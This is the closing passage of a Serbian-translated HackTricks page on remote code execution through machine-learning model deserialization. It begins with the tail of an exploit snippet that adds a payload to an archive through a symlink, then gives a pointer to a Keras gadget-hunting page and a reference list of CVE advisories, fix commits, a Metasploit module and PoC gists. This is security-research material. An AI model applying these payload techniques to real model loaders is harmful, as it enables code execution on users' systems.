    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Detaljna analiza: deserijalizacija .keras formata i potraga za gadžetima

Za fokusirani vodič kroz interne detalje .keras formata, RCE preko Lambda sloja, problem proizvoljnog uvoza u verzijama ≤ 3.8 i otkrivanje gadžeta unutar liste dozvoljenih nakon ispravke, pogledajte:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [OffSec blog – „CVE-2024-12029 – deserijalizacija nepouzdanih podataka u InvokeAI“](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Komit sa ispravkom za InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Dokumentacija modula Metasploit kompanije Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – bezbednosna razmatranja za torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI blog – CVE-2025-23298: postizanje daljinskog izvršavanja koda u NVIDIA Merlinu](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI bezbednosno obaveštenje: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Komit sa ispravkom za Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Ranjivi učitavač pre ispravke (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [PoC zlonamernog kontrolnog punkta (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Učitavač nakon ispravke (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers библиотека компаније Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Daljinsko izvršavanje koda pomoću savremenih AI/ML formata i biblioteka](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Dokumentacija za Hydra instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Komit sa listom zabranjenih stavki za Hydra (upozorenje o RCE-u)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – Od SQLi-ja do RCE-a: iskorišćavanje LangGraph-ovog Checkpointer-a](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Iskorišćavanje grešaka Archive Slip za pronalaženje vrednih AI/ML nagrada](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk bezbednosno obaveštenje i dokaz koncepta za PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow izvor – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – krajnje tačke za preuzimanje i otpremanje artefakata](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly taksonomija za izbegavanje statičkog skenera MLTracer](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – otkrivanje zlonamernih modela pomoću MLTracer-a](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch implementacija skladišta `_load_from_bytes`](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle mapiranje kompatibilnosti za `find_class`](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` mapiranje uvoza](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP модул за приступ: правила дозвољавања/одбијања по принципу првог поклапања](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
